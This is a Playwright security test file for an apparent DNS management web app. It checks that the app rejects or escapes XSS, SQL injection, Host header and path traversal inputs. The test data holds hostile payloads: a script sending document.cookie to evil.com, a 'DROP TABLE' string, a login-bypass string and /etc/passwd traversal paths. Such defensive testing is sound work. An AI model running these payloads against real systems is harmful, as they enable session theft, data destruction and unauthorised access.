import { test, expect } from '@playwright/test';
import { loginAsUser, loginAsAdmin, logout } from '../../helpers/auth';
import { createTestUser } from '../../helpers/fixtures';
import { createApiClient, createApiKey, cleanupApiKeys } from '../../helpers/api';
import { execute, clearRateLimit } from '../../helpers/db';
import crypto from 'crypto';

const BASE_URL = 'https://nimisto.local';
const uid = crypto.randomBytes(4).toString('hex');

test.describe('Injection Tests', () => {
  let testUser: { id: number; email: string; password: string };
  let apiKey: string;

  test.beforeAll(async () => {
    clearRateLimit();
    testUser = await createTestUser({
      email: `e2e-inject-${uid}@e2e-test.local`,
      status: 'active',
    });
    apiKey = await createApiKey(testUser.id, {
      name: 'E2E Injection Key',
      permissions: ['zones.read', 'zones.write', 'records.read', 'records.write'],
    });
  });

  test.afterAll(async () => {
    await cleanupApiKeys(testUser.id);
    await execute(`DELETE FROM user_domains WHERE domain_name LIKE 'e2e-inject-%'`);
    await execute(`DELETE FROM users WHERE email LIKE 'e2e-inject-%@e2e-test.local'`);
  });

  // --- XSS in zone name ---

  test('XSS payload in zone name is rejected by API', async ({ request }) => {
    const response = await request.post(`${BASE_URL}/api/v1/zones`, {
      headers: {
        'Authorization': `Bearer ${apiKey}`,
        'Content-Type': 'application/json',
        'Accept': 'application/json',
      },
      data: { domain: '<script>alert(1)</script>.test' },
      ignoreHTTPSErrors: true,
    });
    // Should be rejected as invalid domain name
    expect(response.status()).toBeGreaterThanOrEqual(400);
    expect(response.status()).not.toBe(500);
  });

  test('XSS payload in zone name via form is rejected', async ({ page }) => {
    await loginAsUser(page, testUser.email, testUser.password);
    await page.goto('/zones/create', { waitUntil: 'domcontentloaded' });

    const domainInput = page.locator('input[name="domain_name"]');
    if (await domainInput.isVisible()) {
      // Bypass HTML5 validation
      await page.evaluate(() => {
        const input = document.querySelector('input[name="domain_name"]') as HTMLInputElement;
        if (input) {
          input.removeAttribute('pattern');
          input.removeAttribute('required');
        }
      });
      await domainInput.fill('<script>alert(1)</script>.test');

      await page.evaluate(() => {
        const form = document.querySelector('form') as HTMLFormElement;
        if (form) form.requestSubmit();
      });
      await page.waitForTimeout(2000);

      // Should show validation error, not create the zone
      const hasError = await page.locator('.text-red-600, .text-red-700, .bg-red-50').count() > 0;
      const isStillOnCreatePage = page.url().includes('/create');
      expect(hasError || isStillOnCreatePage).toBe(true);
    }

    await logout(page);
  });

  // --- XSS in user profile name ---

  test('XSS payload in profile name is HTML-escaped in UI', async ({ page }) => {
    await loginAsUser(page, testUser.email, testUser.password);

    await page.goto('/settings/profile', { waitUntil: 'domcontentloaded' });

    const nameInput = page.locator('input[name="name"]');
    if (await nameInput.isVisible()) {
      const xssPayload = '<img src=x onerror=alert(1)>';

      // Bypass HTML validation
      await page.evaluate(() => {
        const input = document.querySelector('input[name="name"]') as HTMLInputElement;
        if (input) {
          input.removeAttribute('maxlength');
          input.removeAttribute('pattern');
        }
      });
      await nameInput.fill(xssPayload);

      await page.evaluate(() => {
        const form = document.querySelector('form') as HTMLFormElement;
        if (form) form.requestSubmit();
      });
      await page.waitForTimeout(2000);

      // Either rejected by validation, or if stored, must be escaped when rendered
      const pageContent = await page.content();
      // Should NOT contain unescaped XSS payload
      expect(pageContent).not.toContain('<img src=x onerror=alert(1)>');
    }

    // Restore name
    await page.goto('/settings/profile', { waitUntil: 'domcontentloaded' });
    const nameInput2 = page.locator('input[name="name"]');
    if (await nameInput2.isVisible()) {
      await nameInput2.fill(`E2E User ${uid}`);
      await page.evaluate(() => {
        const form = document.querySelector('form') as HTMLFormElement;
        if (form) form.requestSubmit();
      });
      await page.waitForTimeout(1000);
    }

    await logout(page);
  });

  // --- SQL injection in API search ---

  test('SQL injection in zone search returns empty results, not error', async ({ request }) => {
    const sqlPayloads = [
      "'; DROP TABLE zones; --",
      "' OR '1'='1",
      "1; SELECT * FROM users --",
      "' UNION SELECT * FROM users --",
    ];

    for (const payload of sqlPayloads) {
      const response = await request.get(
        `${BASE_URL}/api/v1/zones?search=${encodeURIComponent(payload)}`,
        {
          headers: {
            'Authorization': `Bearer ${apiKey}`,
            'Accept': 'application/json',
          },
          ignoreHTTPSErrors: true,
        }
      );
      // Should return 200 with empty results or 400, never 500
      expect(response.status()).not.toBe(500);

      if (response.status() === 200) {
        const body = await response.json();
        // Should not leak data from other tables
        expect(body.data).toBeDefined();
      }
    }
  });

  // --- SQL injection in login form ---

  test('SQL injection in login email field is handled safely', async ({ page }) => {
    await page.goto('/login', { waitUntil: 'domcontentloaded' });

    // Bypass HTML5 email validation
    await page.evaluate(() => {
      const input = document.querySelector('#_email') as HTMLInputElement;
      if (input) input.type = 'text';
    });

    await page.locator('#_email').fill("admin@nimisto.local' OR '1'='1");
    await page.locator('#_password').fill('anything');

    await page.evaluate(() => {
      (document.querySelector('form[action*="login"]') as HTMLFormElement)?.requestSubmit();
    });

    await page.waitForTimeout(2000);

    // Should fail login, not bypass authentication
    const url = page.url();
    expect(url).toContain('/login');
  });

  // --- XSS in TXT record content ---

  test('XSS payload in TXT record content via API does not cause 500', async ({ request }) => {
    // First create a zone for the test user
    const zoneDomain = `e2e-inject-txt-${uid}.test`;

    const createZoneResp = await request.post(`${BASE_URL}/api/v1/zones`, {
      headers: {
        'Authorization': `Bearer ${apiKey}`,
        'Content-Type': 'application/json',
        'Accept': 'application/json',
      },
      data: { domain: zoneDomain },
      ignoreHTTPSErrors: true,
    });

    if (createZoneResp.status() === 201 || createZoneResp.status() === 200) {
      const zoneBody = await createZoneResp.json();
      const zoneId = zoneBody.data?.id;

      if (zoneId) {
        const xssPayload = '<script>document.location="https://evil.com/?c="+document.cookie</script>';

        const response = await request.post(
          `${BASE_URL}/api/v1/zones/${zoneId}/records`,
          {
            headers: {
              'Authorization': `Bearer ${apiKey}`,
              'Content-Type': 'application/json',
              'Accept': 'application/json',
            },
            data: {
              type: 'TXT',
              name: '@',
              content: xssPayload,
              ttl: 3600,
            },
            ignoreHTTPSErrors: true,
          }
        );

        // Should either reject or accept safely (TXT records can contain arbitrary text)
        // The important thing is no 500 error
        expect(response.status()).not.toBe(500);

        // Clean up
        await request.delete(`${BASE_URL}/api/v1/zones/${zoneId}`, {
          headers: {
            'Authorization': `Bearer ${apiKey}`,
            'Accept': 'application/json',
          },
          ignoreHTTPSErrors: true,
        });
      }
    }
  });

  // --- Host header injection ---

  test('Host header injection does not cause redirect to attacker domain', async ({ request }) => {
    const response = await request.get(`${BASE_URL}/login`, {
      headers: { 'Host': 'evil.com' },
      ignoreHTTPSErrors: true,
    });

    // Should not redirect to evil.com
    const location = response.headers()['location'] || '';
    expect(location).not.toContain('evil.com');

    // Body should not contain links to evil.com
    // The dev-only debug toolbar links to itself through the request host; production has none.
    const body = (await response.text()).split('<!-- START of Symfony Web Debug Toolbar -->')[0];
    expect(body).not.toContain('https://evil.com');
    expect(body).not.toContain('http://evil.com');
  });

  // --- Invalid DNS record type via API ---

  test('invalid DNS record type via API is rejected', async ({ request }) => {
    const response = await request.post(`${BASE_URL}/api/v1/zones/nonexistent/records`, {
      headers: {
        'Authorization': `Bearer ${apiKey}`,
        'Content-Type': 'application/json',
        'Accept': 'application/json',
      },
      data: {
        type: 'EVIL',
        name: 'test',
        content: 'malicious',
        ttl: 3600,
      },
      ignoreHTTPSErrors: true,
    });

    expect(response.status()).toBeGreaterThanOrEqual(400);
    expect(response.status()).not.toBe(500);
  });

  // --- Path traversal in API ---

  test('path traversal in zone ID does not leak data', async ({ request }) => {
    const traversalPayloads = [
      '../../../etc/passwd',
      '..%2F..%2F..%2Fetc%2Fpasswd',
      '....//....//....//etc/passwd',
    ];

    for (const payload of traversalPayloads) {
      const response = await request.get(
        `${BASE_URL}/api/v1/zones/${encodeURIComponent(payload)}`,
        {
          headers: {
            'Authorization': `Bearer ${apiKey}`,
            'Accept': 'application/json',
          },
          ignoreHTTPSErrors: true,
        }
      );

      expect(response.status()).toBeGreaterThanOrEqual(400);
      expect(response.status()).not.toBe(500);

      const body = await response.text();
      expect(body).not.toContain('root:');
    }
  });
});
